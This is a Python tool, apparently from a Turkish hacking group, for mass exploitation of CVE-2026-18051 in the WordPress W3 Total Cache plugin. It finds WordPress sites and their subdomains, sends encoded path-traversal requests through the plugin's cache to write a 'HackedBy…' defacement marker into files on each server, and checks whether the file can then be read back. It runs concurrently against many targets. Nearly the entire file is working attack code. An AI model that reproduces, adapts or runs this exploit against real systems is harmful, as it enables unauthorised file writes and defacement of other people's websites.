#!/usr/bin/env python3
import argparse
import concurrent.futures
import gzip
import html
import http.client
import ipaddress
import os
import re
import ssl
import sys
import threading
import time
import zlib
from dataclasses import dataclass, field
from typing import Optional
from urllib.parse import quote, quote_plus, urlparse

import requests
import urllib3
from urllib3.exceptions import InsecureRequestWarning

urllib3.disable_warnings(InsecureRequestWarning)

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

CVE_ID = "CVE-2026-18051"
PROOF_TEXT = (os.environ.get("ZAFIYET_PROOF_TEXT") or "HackedByAniviaTurkHackTeam & Anka Team").strip() or "HackedByAniviaTurkHackTeam & Anka Team"
UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
)
GREEN = "\033[92m"
RED = "\033[91m"
BLUE = "\033[94m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
DIM = "\033[2m"
BOLD = "\033[1m"
RESET = "\033[0m"

MAX_BODY = 524288
FIXED_VERSION = (2, 10, 5)
DOCROOT_DEPTH = 6
BELOW_DOCROOT = ("wp-content", "cache", "page_enhanced")
CRT_API = "https://crt.name/v1/search"

WP_HTML_PATTERNS = (
    re.compile(
        r"<meta\b[^>]*\bname=[\"']generator[\"'][^>]*\bcontent=[\"']wordpress(?:\s|[\"'/])",
        re.I,
    ),
    re.compile(
        r"<meta\b[^>]*\bcontent=[\"']wordpress(?:\s|[\"'/])[^>]*\bname=[\"']generator[\"']",
        re.I,
    ),
    re.compile(
        r"<(?:link|script|img|form|iframe|source|video|audio|object|embed|input)\b[^>]*"
        r"\b(?:href|src|action|content|srcset|data-src)=[\"'][^\"']*(?:wp-content/|wp-includes/)",
        re.I,
    ),
    re.compile(
        r"<(?:link|script|form)\b[^>]*"
        r"\b(?:href|src|action)=[\"'][^\"']*wp-json(?:/|[\"'?])",
        re.I,
    ),
    re.compile(r"<link\b[^>]*\bhref=[\"'][^\"']*xmlrpc\.php(?:[\"'?])", re.I),
    re.compile(r"<link\b[^>]*\brel=[\"']https://api\.w\.org/?[\"']", re.I),
    re.compile(r"<link\b[^>]*\brel=[\"'](?:EditURI|wlwmanifest)[\"']", re.I),
    re.compile(r"<script\b[^>]*\bsrc=[\"'][^\"']*wp-emoji-release", re.I),
)
W3TC_HTML_RE = re.compile(
    r"<(?:link|script|img|iframe)\b[^>]*\b(?:href|src)=[\"'][^\"']*w3-total-cache",
    re.I,
)
W3TC_COMMENT_RE = re.compile(r"<!--[^>]*w3\s*total\s*cache", re.I)
README_MARKERS = ("w3 total cache", "w3-total-cache")

HOST_RE = re.compile(
    r"^(?=.{1,253}$)(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+"
    r"[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?$"
)
STABLE_RE = re.compile(r"stable\s+tag\s*:\s*([0-9]+(?:\.[0-9]+)*)", re.I)
CHARSET_RE = re.compile(r"charset\s*=\s*[\"']?([^;\"'\s]+)", re.I)

SSL_CONTEXT = ssl.create_default_context()
SSL_CONTEXT.check_hostname = False
SSL_CONTEXT.verify_mode = ssl.CERT_NONE


@dataclass(frozen=True)
class Endpoint:
    scheme: str
    host: str
    port: int
    prefix: str

    @property
    def netloc(self) -> str:
        host = f"[{self.host}]" if ":" in self.host else self.host
        default = 443 if self.scheme == "https" else 80
        if self.port == default:
            return host
        return f"{host}:{self.port}"

    @property
    def origin(self) -> str:
        return f"{self.scheme}://{self.netloc}"

    @property
    def base(self) -> str:
        return self.origin + self.prefix


@dataclass(frozen=True)
class Target:
    host: str
    port: Optional[int]
    tls: Optional[bool]
    prefix: str


@dataclass
class Reply:
    status: int
    url: str
    headers: dict
    text: str
    error: str = ""


@dataclass
class Result:
    target: Target
    state: str
    base: str = ""
    version: str = ""
    detail: str = ""
    proof: str = ""
    marker: str = ""


@dataclass
class Options:
    workers: int
    timeout: float
    depth: int
    read_path: Optional[str]
    claimed: set = field(default_factory=set)
    claim_lock: threading.Lock = field(default_factory=threading.Lock)


def banner() -> None:
    B, W, R = "\033[1m", "\033[97m", "\033[0m"
    yari = [
        "▄                   ",
        "██▄                ▄",
        "▀███▄▄            ██",
        " ▀██████▄▄        ▄█",
        "  ▀▀████████▄▄   ▄██",
        "     ▀▀▀█████████████",
        "         ▀▀▀█████████",
        "              ▄█████",
        "            ▄██▀ ▄██",
        "          ▄▀▀   █▀ █",
    ]
    renkler = [226, 220, 214, 208, 202, 196, 196, 160, 124, 88]
    print(file=sys.stderr)
    for s, n in zip(yari, renkler):
        print(f"    {B}\033[38;5;{n}m{s}{s[::-1]}{R}", file=sys.stderr)
    print(f"\n    {B}{W}{'A N K A   T E A M'.center(40)}{R}", file=sys.stderr)
    print(f"    \033[38;5;208m{'[ kynux ]'.center(40)}{R}\n", file=sys.stderr)


def _ascii_host(host: str) -> str:
    value = (host or "").strip().rstrip(".").lower()
    if not value or ":" in value:
        return value
    try:
        return value.encode("idna").decode("ascii")
    except UnicodeError:
        return value


def _normalize_prefix(path: str) -> str:
    value = re.sub(r"/+", "/", path or "")
    value = value.rstrip("/")
    if not value:
        return ""
    return value if value.startswith("/") else "/" + value


def _is_ip(value: str) -> bool:
    try:
        ipaddress.ip_address(value.strip("[]"))
        return True
    except ValueError:
        return False


def _tls_override(args) -> Optional[bool]:
    if args.tls:
        return True
    if args.no_tls:
        return False
    return None


def _parse_target(raw: str, default_port: Optional[int], tls: Optional[bool]) -> Optional[Target]:
    value = raw.strip()
    if not value:
        return None
    if "://" in value:
        parsed = urlparse(value)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            return None
        scheme_tls = parsed.scheme == "https"
        use_tls = scheme_tls if tls is None else tls
        port = parsed.port or default_port or (443 if scheme_tls else 80)
        host = _ascii_host(parsed.hostname)
        if not host:
            return None
        return Target(host, port, use_tls, _normalize_prefix(parsed.path))
    host_part = value
    prefix = ""
    if "/" in value:
        host_part, path_part = value.split("/", 1)
        prefix = _normalize_prefix("/" + path_part)
    port = default_port
    host = host_part
    if host_part.startswith("["):
        match = re.match(r"^\[([^\]]+)\](?::(\d+))?$", host_part)
        if match:
            host = match.group(1)
            if match.group(2):
                port = int(match.group(2))
    elif host_part.count(":") == 1:
        left, right = host_part.rsplit(":", 1)
        if right.isdigit():
            host, port = left, int(right)
    host = _ascii_host(host)
    if not host:
        return None
    return Target(host, port, tls, prefix)


def _endpoints_for(target: Target):
    if target.tls is None:
        schemes = ("https", "http")
    elif target.tls:
        schemes = ("https",)
    else:
        schemes = ("http",)
    result = []
    for scheme in schemes:
        port = target.port or (443 if scheme == "https" else 80)
        result.append(Endpoint(scheme, target.host, port, target.prefix))
    return result


def _decode_text(data: bytes, content_type: str, content_encoding: str) -> str:
    encoding = (content_encoding or "").lower()
    try:
        if "gzip" in encoding:
            data = gzip.decompress(data)
        elif "deflate" in encoding:
            data = zlib.decompress(data)
    except Exception:
        pass
    charset = "utf-8"
    match = CHARSET_RE.search(content_type or "")
    if match:
        charset = match.group(1)
    try:
        return data.decode(charset, "ignore")
    except LookupError:
        return data.decode("utf-8", "ignore")


def _proof_segment(text: Optional[str] = None) -> str:
    value = (PROOF_TEXT if text is None else text or "").strip()
    segment = quote(value, safe="")
    if segment in (".", ".."):
        segment = segment.replace(".", "%2E")
    return segment


def _proof_forms(text: Optional[str] = None):
    base = (PROOF_TEXT if text is None else text or "").strip()
    if not base:
        return ()
    values = [base, quote(base, safe=""), quote_plus(base)]
    escaped = html.escape(base, quote=False)
    if escaped != base:
        values.extend((escaped, quote(escaped, safe="")))
    forms = []
    for value in values:
        if value and value not in forms:
            forms.append(value)
    return tuple(forms)


def _contains_proof(text: str, marker: Optional[str] = None) -> bool:
    if not text:
        return False
    haystack = text.lower()
    return any(form.lower() in haystack for form in _proof_forms(marker))


def _http_get(sess, url: str, timeout: float, allow_redirects: bool = True) -> Reply:
    response = sess.get(
        url,
        timeout=(min(3.0, timeout), timeout),
        allow_redirects=allow_redirects,
        verify=False,
        stream=True,
    )
    try:
        data = bytearray()
        for chunk in response.iter_content(8192):
            if not chunk:
                continue
            data.extend(chunk)
            if len(data) >= MAX_BODY:
                break
        headers = {k.lower(): v for k, v in response.headers.items()}
        text = _decode_text(bytes(data), headers.get("content-type", ""), "")
        return Reply(response.status_code, response.url, headers, text)
    finally:
        response.close()


def _url_host(url: str) -> str:
    parsed = urlparse(url or "")
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        return ""
    return _ascii_host(parsed.hostname)


def _same_host(requested: str, url: str) -> bool:
    host = _url_host(url)
    return bool(host) and host.removeprefix("www.") == requested.removeprefix("www.")


def _looks_wordpress(reply: Reply) -> bool:
    if reply.status <= 0:
        return False
    link = reply.headers.get("link", "").lower()
    pingback = reply.headers.get("x-pingback", "").lower()
    if "wp-json" in link or "xmlrpc.php" in pingback:
        return True
    return any(pattern.search(reply.text) for pattern in WP_HTML_PATTERNS)


def _looks_wp_login(reply: Reply) -> bool:
    if reply.status != 200:
        return False
    text = reply.text.lower()
    if 'id="loginform"' in text or "id='loginform'" in text:
        return True
    if 'name="log"' in text and ("wp-submit" in text or "wp-login.php" in text):
        return True
    return False


def _looks_wp_json(reply: Reply) -> bool:
    if reply.status != 200:
        return False
    text = reply.text
    ctype = reply.headers.get("content-type", "").lower()
    if "json" not in ctype and not text.lstrip().startswith("{"):
        return False
    return '"wp/v2"' in text or ('"namespaces"' in text and '"routes"' in text)


def _has_marker(reply: Reply, markers) -> bool:
    text = reply.text.lower()
    return any(marker in text for marker in markers)


def _shows_w3tc(reply: Reply) -> bool:
    return bool(W3TC_HTML_RE.search(reply.text) or W3TC_COMMENT_RE.search(reply.text))


def _canonical_endpoint(endpoint: Endpoint, final_url: str) -> Endpoint:
    parsed = urlparse(final_url or "")
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        return endpoint
    host = _ascii_host(parsed.hostname)
    if host.removeprefix("www.") != endpoint.host.removeprefix("www."):
        return endpoint
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    return Endpoint(parsed.scheme, host, port, endpoint.prefix)


def _detect_wordpress(target: Target, sess, opts: Options):
    last_error = ""
    last_ep = None
    last_home = None
    for endpoint in _endpoints_for(target):
        root = endpoint.base + "/"
        try:
            home = _http_get(sess, root, opts.timeout, True)
        except requests.RequestException as exc:
            last_error = exc.__class__.__name__
            continue
        last_ep, last_home = endpoint, home
        home_ok = _same_host(endpoint.host, home.url)
        if home_ok and _looks_wordpress(home):
            return _canonical_endpoint(endpoint, home.url), home, True, ""
        for path, checker in (
            ("/wp-login.php", _looks_wp_login),
            ("/wp-json/", _looks_wp_json),
        ):
            try:
                reply = _http_get(sess, endpoint.base + path, opts.timeout, True)
            except requests.RequestException:
                continue
            if _same_host(endpoint.host, reply.url) and checker(reply):
                return _canonical_endpoint(endpoint, reply.url), reply, True, ""
        if home_ok and 0 < home.status < 400:
            return endpoint, home, False, ""
        last_error = f"HTTP {home.status}" if home_ok else "farklı adrese yönlendirme"
    if last_ep is not None:
        return last_ep, last_home, False, last_error
    return None, None, False, last_error or "ulaşılamıyor"


def _version_tuple(value: str):
    parts = []
    for piece in value.split("."):
        match = re.match(r"\d+", piece)
        parts.append(int(match.group()) if match else 0)
    while len(parts) < 3:
        parts.append(0)
    return tuple(parts)


def _detect_w3tc(sess, endpoint: Endpoint, home: Reply, opts: Options):
    seen = _shows_w3tc(home)
    url = endpoint.base + "/wp-content/plugins/w3-total-cache/readme.txt"
    try:
        reply = _http_get(sess, url, opts.timeout, False)
    except requests.RequestException:
        return seen, None, None
    if reply.status == 200:
        match = STABLE_RE.search(reply.text)
        if match:
            version = match.group(1)
            return True, version, _version_tuple(version)
        if seen or _has_marker(reply, README_MARKERS):
            return True, None, None
        return False, None, None
    if seen and reply.status in (401, 403, 406, 429):
        return True, None, None
    return seen, None, None


def _raw_get(endpoint: Endpoint, path: str, timeout: float) -> Reply:
    default_port = 443 if endpoint.scheme == "https" else 80
    host_header = f"[{endpoint.host}]" if ":" in endpoint.host else endpoint.host
    if endpoint.port != default_port:
        host_header = f"{host_header}:{endpoint.port}"
    headers = {
        "User-Agent": UA,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7",
        "Accept-Encoding": "identity",
        "Connection": "close",
        "Host": host_header,
    }
    url = endpoint.origin + path
    last_error = ""
    for attempt in range(3):
        if endpoint.scheme == "https":
            conn = http.client.HTTPSConnection(
                endpoint.host, endpoint.port, timeout=timeout, context=SSL_CONTEXT
            )
        else:
            conn = http.client.HTTPConnection(endpoint.host, endpoint.port, timeout=timeout)
        try:
            conn.request("GET", path, headers=headers)
            response = conn.getresponse()
            data = response.read(MAX_BODY)
            response_headers = {k.lower(): v for k, v in response.getheaders()}
            text = _decode_text(
                data,
                response_headers.get("content-type", ""),
                response_headers.get("content-encoding", ""),
            )
            return Reply(response.status, url, response_headers, text)
        except (OSError, http.client.HTTPException, ssl.SSLError) as exc:
            last_error = f"{exc.__class__.__name__}: {exc}"[:140]
            if attempt < 2:
                time.sleep(0.4 * (attempt + 1))
        finally:
            conn.close()
    return Reply(0, url, {}, "", last_error)


def _effective_depth(endpoint: Endpoint, opts: Options) -> int:
    extra = len([part for part in endpoint.prefix.split("/") if part])
    return opts.depth + extra


def _read_paths(endpoint: Endpoint, opts: Options):
    if opts.read_path:
        path = opts.read_path
        return (path if path.startswith("/") else "/" + path,)
    below = DOCROOT_DEPTH - opts.depth
    if below < 0 or below > len(BELOW_DOCROOT):
        dirs = ()
    else:
        dirs = BELOW_DOCROOT[:below]
    base = endpoint.prefix + "".join("/" + part for part in dirs) + "/"
    if endpoint.scheme == "https":
        names = ("_index_slash_ssl.html", "_index_slash.html")
    else:
        names = ("_index_slash.html", "_index_slash_ssl.html")
    return tuple(base + name for name in names)


def _find_existing_proof(sess, endpoint: Endpoint, opts: Options):
    for path in _read_paths(endpoint, opts):
        try:
            reply = _http_get(sess, endpoint.origin + path, opts.timeout, False)
        except requests.RequestException:
            continue
        if reply.status != 200:
            continue
        if _contains_proof(reply.text):
            return endpoint.origin + path, PROOF_TEXT
    return None


def _exploit(endpoint: Endpoint, opts: Options, sess=None):
    depth = _effective_depth(endpoint, opts)
    search = endpoint.prefix + "/search/" + _proof_segment()
    read_paths = _read_paths(endpoint, opts)
    prime = _raw_get(endpoint, search + "/", opts.timeout)
    prime_status = prime.status
    prime_error = prime.error
    if prime_status != 200 and prime_status == 0 and sess is not None:
        try:
            fallback = _http_get(sess, endpoint.origin + search + "/", opts.timeout, False)
            prime_status = fallback.status
            prime_error = ""
        except requests.RequestException as exc:
            prime_error = f"{exc.__class__.__name__}: {exc}"[:140]
    if prime_status != 200:
        reason = f" ({prime_error})" if prime_error else ""
        return False, "", f"prime HTTP {prime_status}{reason}"
    variants = (
        search + "/" + ("%2e%2e%5c" * depth),
        search + ("\\.." * depth) + "\\",
        search + ("%5C.." * depth) + "%5C",
    )
    last_status = 0
    last_error = ""
    for variant in variants:
        response = _raw_get(endpoint, variant, opts.timeout)
        last_status = response.status
        if response.error:
            last_error = response.error
        if response.status != 200:
            continue
        for read_path in read_paths:
            check = _raw_get(endpoint, read_path, opts.timeout)
            if check.status == 0 and sess is not None:
                try:
                    check = _http_get(sess, endpoint.origin + read_path, opts.timeout, False)
                except requests.RequestException:
                    pass
            if check.status == 200 and _contains_proof(check.text):
                return True, endpoint.origin + read_path, ""
    reason = f" ({last_error})" if last_error and last_status == 0 else ""
    return False, "", f"traversal HTTP {last_status}{reason}"


def _verify_url(url: str, timeout: float, marker: str = PROOF_TEXT) -> bool:
    if not url or not marker:
        return False
    try:
        response = requests.get(
            url,
            headers={"User-Agent": UA, "Accept-Encoding": "identity"},
            timeout=(min(3.0, timeout), timeout),
            allow_redirects=False,
            verify=False,
        )
    except requests.RequestException:
        return False
    if response.status_code != 200:
        return False
    text = _decode_text(
        response.content,
        response.headers.get("content-type", ""),
        "",
    )
    return _contains_proof(text, marker)


def _normalize_apex(value: str) -> str:
    raw = (value or "").strip()
    if "://" in raw:
        host = urlparse(raw).hostname or ""
    else:
        host = raw.split("/", 1)[0]
        if "@" in host:
            host = host.rsplit("@", 1)[1]
        if host.count(":") == 1 and host.rsplit(":", 1)[1].isdigit():
            host = host.rsplit(":", 1)[0]
    host = _ascii_host(host)
    if host.startswith("www."):
        host = host[4:]
    return host


def _process_target(target: Target, opts: Options) -> Result:
    sess = requests.Session()
    sess.headers.update(
        {
            "User-Agent": UA,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7",
            "Accept-Encoding": "gzip, deflate",
        }
    )
    try:
        endpoint, home, is_wp, error = _detect_wordpress(target, sess, opts)
        if endpoint is None:
            return Result(target, "unreachable", detail=error)
        base = endpoint.base
        if not is_wp:
            return Result(target, "not_wp", base=base)
        endpoint_key = (endpoint.scheme, endpoint.host, endpoint.port, endpoint.prefix)
        with opts.claim_lock:
            if endpoint_key in opts.claimed:
                return Result(target, "duplicate", base=base)
            opts.claimed.add(endpoint_key)
        present, version, parsed = _detect_w3tc(sess, endpoint, home, opts)
        if not present:
            return Result(target, "wp_no_w3tc", base=base)
        if parsed is not None and parsed >= FIXED_VERSION:
            return Result(target, "patched", base=base, version=version or "")
        existing = _find_existing_proof(sess, endpoint, opts)
        if existing:
            proof, marker = existing
            if not _verify_url(proof, opts.timeout, marker):
                time.sleep(0.4)
            if _verify_url(proof, opts.timeout, marker):
                return Result(
                    target,
                    "vulnerable",
                    base=base,
                    version=version or "",
                    detail="mevcut",
                    proof=proof,
                    marker=marker,
                )
        ok, proof, detail = _exploit(endpoint, opts, sess)
        if ok:
            if not _verify_url(proof, opts.timeout):
                time.sleep(0.4)
            if _verify_url(proof, opts.timeout):
                return Result(
                    target,
                    "vulnerable",
                    base=base,
                    version=version or "",
                    detail="yazıldı",
                    proof=proof,
                    marker=PROOF_TEXT,
                )
            detail = "url doğrulanamadı"
        return Result(
            target,
            "not_confirmed",
            base=base,
            version=version or "",
            detail=detail,
        )
    finally:
        sess.close()


def _safe_process(target: Target, opts: Options) -> Result:
    try:
        return _process_target(target, opts)
    except Exception as exc:
        return Result(target, "unreachable", detail=f"{exc.__class__.__name__}: {exc}"[:160])


def _fetch_subdomains(apex: str, timeout: float):
    last_exc = None
    for attempt in range(3):
        try:
            with requests.get(
                CRT_API,
                params={"apex": apex},
                headers={"User-Agent": UA, "Accept": "text/plain"},
                timeout=timeout,
                stream=True,
                verify=False,
            ) as response:
                response.raise_for_status()
                seen = set()
                result = []
                for line in response.iter_lines(decode_unicode=True):
                    sub = (line or "").strip().lower().rstrip(".")
                    if not sub or sub.startswith("*.") or sub in seen:
                        continue
                    if sub != apex and not sub.endswith("." + apex):
                        continue
                    if not HOST_RE.match(sub):
                        continue
                    seen.add(sub)
                    result.append(sub)
                return result
        except requests.RequestException as exc:
            last_exc = exc
            if attempt < 2:
                time.sleep(1.0 * (attempt + 1))
    raise last_exc


def _build_targets(args):
    tls = _tls_override(args)
    if args.subdomain is not None:
        apex = _normalize_apex(args.subdomain)
        if not apex or _is_ip(apex) or not HOST_RE.match(apex):
            raise ValueError(f"geçersiz alan adı: {args.subdomain}")
        subdomains = _fetch_subdomains(apex, max(args.timeout, 25.0))
        ordered = []
        seen = set()
        for host in [apex, "www." + apex] + subdomains:
            host = _ascii_host(host)
            if not host or host in seen or not HOST_RE.match(host):
                continue
            if host != apex and not host.endswith("." + apex):
                continue
            seen.add(host)
            ordered.append(host)
        return [Target(host, args.port, tls, "") for host in ordered], "subdomain", apex
    raw = args.tara
    if os.path.isfile(raw):
        targets = []
        with open(raw, "r", encoding="utf-8", errors="replace") as handle:
            for line in handle:
                value = line.strip()
                if not value or value.startswith("#"):
                    continue
                target = _parse_target(value, args.port, tls)
                if target is not None:
                    targets.append(target)
        return targets, "file", ""
    target = _parse_target(raw, args.port, tls)
    if target is None:
        raise ValueError(f"geçersiz hedef: {raw}")
    return [target], "direct", ""


def _print_result(prefix: str, result: Result) -> None:
    if result.state == "vulnerable":
        version = f"  W3TC {result.version}" if result.version else "  W3TC sürümü doğrulanamadı"
        note = "  (mevcut dosya)" if result.detail == "mevcut" else ""
        print(
            f"{prefix} {GREEN}[ZAFİYETLİ]{RESET} {result.proof}{DIM}  "
            f"URL doğrulandı{note}{version}{RESET}"
        )
    elif result.state == "patched":
        print(f"{prefix} {YELLOW}[YAMALI]{RESET}    {result.base}  W3TC {result.version} (>= 2.10.5)")
    elif result.state == "wp_no_w3tc":
        print(f"{prefix} {CYAN}[WP]{RESET}        {result.base}  W3TC yok")
    elif result.state == "not_confirmed":
        print(
            f"{prefix} {RED}[DOĞRULANAMADI]{RESET} {result.base}  "
            f"W3TC {result.version or '?'}  {result.detail}"
        )
    elif result.state == "not_wp":
        print(f"{prefix} {DIM}[-]{RESET}         {result.target.host}  WordPress değil")
    else:
        print(f"{prefix} {RED}[ULAŞILAMADI]{RESET} {result.target.host}  {result.detail}")


def _run(args) -> int:
    workers = max(1, min(args.workers, 200))
    timeout = max(1.0, args.timeout)
    opts = Options(workers=workers, timeout=timeout, depth=args.depth, read_path=args.read_path)
    started = time.perf_counter()
    try:
        targets, mode, apex = _build_targets(args)
    except requests.RequestException as exc:
        print(f"{RED}Subdomain servisine ulaşılamadı: {exc.__class__.__name__}{RESET}")
        return 2
    except (OSError, ValueError) as exc:
        print(f"{RED}Hedef hazırlanamadı: {exc}{RESET}")
        return 2
    if not targets:
        print(f"{RED}Taranacak geçerli hedef bulunamadı.{RESET}")
        return 2
    total = len(targets)
    subdomain_mode = mode == "subdomain"
    mode_text = {
        "subdomain": f"subdomain taraması ({apex})",
        "file": "dosya listesi",
        "direct": "tek hedef",
    }[mode]
    print(
        f"\n{BOLD}{CVE_ID}{RESET}  {mode_text}  |  "
        f"{total} hedef  |  {workers} işçi  |  zaman aşımı {timeout:g} sn\n"
    )
    counts = {
        "vulnerable": 0,
        "patched": 0,
        "wp_no_w3tc": 0,
        "not_confirmed": 0,
        "not_wp": 0,
        "unreachable": 0,
        "duplicate": 0,
    }
    vulnerable = []
    done = 0
    wp_seen = 0
    wp_states = ("vulnerable", "patched", "wp_no_w3tc", "not_confirmed")
    progress = subdomain_mode and sys.stderr.isatty()

    def draw_progress() -> None:
        if progress:
            sys.stderr.write(
                f"\r\033[2K{BOLD}Taranan:{RESET} {done}/{total}  "
                f"{CYAN}WordPress:{RESET} {wp_seen}  "
                f"{GREEN}Zafiyetli:{RESET} {counts['vulnerable']}"
            )
            sys.stderr.flush()

    executor = concurrent.futures.ThreadPoolExecutor(max_workers=workers)
    futures = []
    stopped = False
    try:
        futures = [executor.submit(_safe_process, target, opts) for target in targets]
        for future in concurrent.futures.as_completed(futures):
            result = future.result()
            done += 1
            counts[result.state] = counts.get(result.state, 0) + 1
            if result.state == "duplicate":
                draw_progress()
                continue
            if result.state == "vulnerable":
                vulnerable.append(result)
            is_wp = result.state in wp_states
            if is_wp:
                wp_seen += 1
            if not subdomain_mode:
                _print_result(f"[{done:>5}/{total}]", result)
            elif is_wp:
                if progress:
                    sys.stderr.write("\r\033[2K")
                    sys.stderr.flush()
                _print_result(f"[WP {wp_seen:>3}]", result)
            draw_progress()
    except KeyboardInterrupt:
        stopped = True
        for future in futures:
            future.cancel()
        if progress:
            sys.stderr.write("\r\033[2K")
        print(f"\n{RED}Tarama kullanıcı tarafından durduruldu.{RESET}")
    finally:
        executor.shutdown(wait=not stopped, cancel_futures=stopped)
    if stopped:
        return 130
    if progress:
        sys.stderr.write("\r\033[2K")
        sys.stderr.flush()
    elapsed = time.perf_counter() - started
    wp_total = counts["wp_no_w3tc"] + counts["patched"] + counts["vulnerable"] + counts["not_confirmed"]
    w3tc_total = counts["patched"] + counts["vulnerable"] + counts["not_confirmed"]
    print(f"\n{'=' * 72}")
    print(f" {BOLD}{CVE_ID} TARAMA TAMAMLANDI{RESET}  ({elapsed:.1f} sn)")
    print(
        f" Toplam: {total}  |  WordPress: {wp_total}  |  W3TC: {w3tc_total}  |  "
        f"{GREEN}Zafiyetli: {counts['vulnerable']}{RESET}  |  "
        f"{YELLOW}Yamalı: {counts['patched']}{RESET}  |  "
        f"Doğrulanamadı: {counts['not_confirmed']}"
    )
    print(
        f" WordPress (W3TC yok): {counts['wp_no_w3tc']}  |  "
        f"WordPress değil: {counts['not_wp']}  |  Ulaşılamadı: {counts['unreachable']}  |  "
        f"Yinelenen: {counts['duplicate']}"
    )
    print(f"{'=' * 72}")
    if vulnerable:
        print(f"\n{GREEN}Zafiyetli ve URL'si doğrulanmış hedefler:{RESET}")
        for result in vulnerable:
            marker = result.marker or PROOF_TEXT
            state = "mevcut" if result.detail == "mevcut" else "yazıldı"
            print(f"  {GREEN}{result.proof}{RESET}  {DIM}({marker} {state}){RESET}")
    print()
    return 0 if vulnerable else 1


def _build_parser():
    parser = argparse.ArgumentParser(description=f"{CVE_ID} WordPress / W3 Total Cache tarayıcı")
    source = parser.add_mutually_exclusive_group(required=True)
    source.add_argument(
        "--tara",
        metavar="HEDEF",
        help="Tam URL, IP veya hedef listesi dosyası (doğrudan tarama)",
    )
    source.add_argument(
        "--subdomain",
        metavar="ALAN_ADI",
        help="Alan adının subdomainlerini bulur, yalnız WordPress olanları tarar ve URL doğrular",
    )
    parser.add_argument("--workers", type=int, default=64, help="Eşzamanlı işçi sayısı (varsayılan: 64)")
    parser.add_argument("--timeout", type=float, default=6.0, help="İstek zaman aşımı, saniye (varsayılan: 6)")
    parser.add_argument(
        "--depth",
        type=int,
        default=DOCROOT_DEPTH,
        help="Önbellek ağacından çıkılacak dizin sayısı (varsayılan: 6)",
    )
    parser.add_argument(
        "--read-path",
        default=None,
        help="Yazılan dosyanın okunacağı web köküne göre yol",
    )
    parser.add_argument("--port", type=int, default=None, help="Varsayılan port")
    tls_group = parser.add_mutually_exclusive_group()
    tls_group.add_argument("--tls", action="store_true", help="TLS zorla")
    tls_group.add_argument("--no-tls", action="store_true", help="Düz HTTP zorla")
    return parser


def main() -> int:
    banner()
    parser = _build_parser()
    args = parser.parse_args()
    if args.depth < 1 or args.depth > 12:
        print(f"{RED}--depth 1 ile 12 arasında olmalı.{RESET}")
        return 2
    if args.port is not None and not (1 <= args.port <= 65535):
        print(f"{RED}--port 1 ile 65535 arasında olmalı.{RESET}")
        return 2
    return _run(args)


if __name__ == "__main__":
    sys.exit(main())
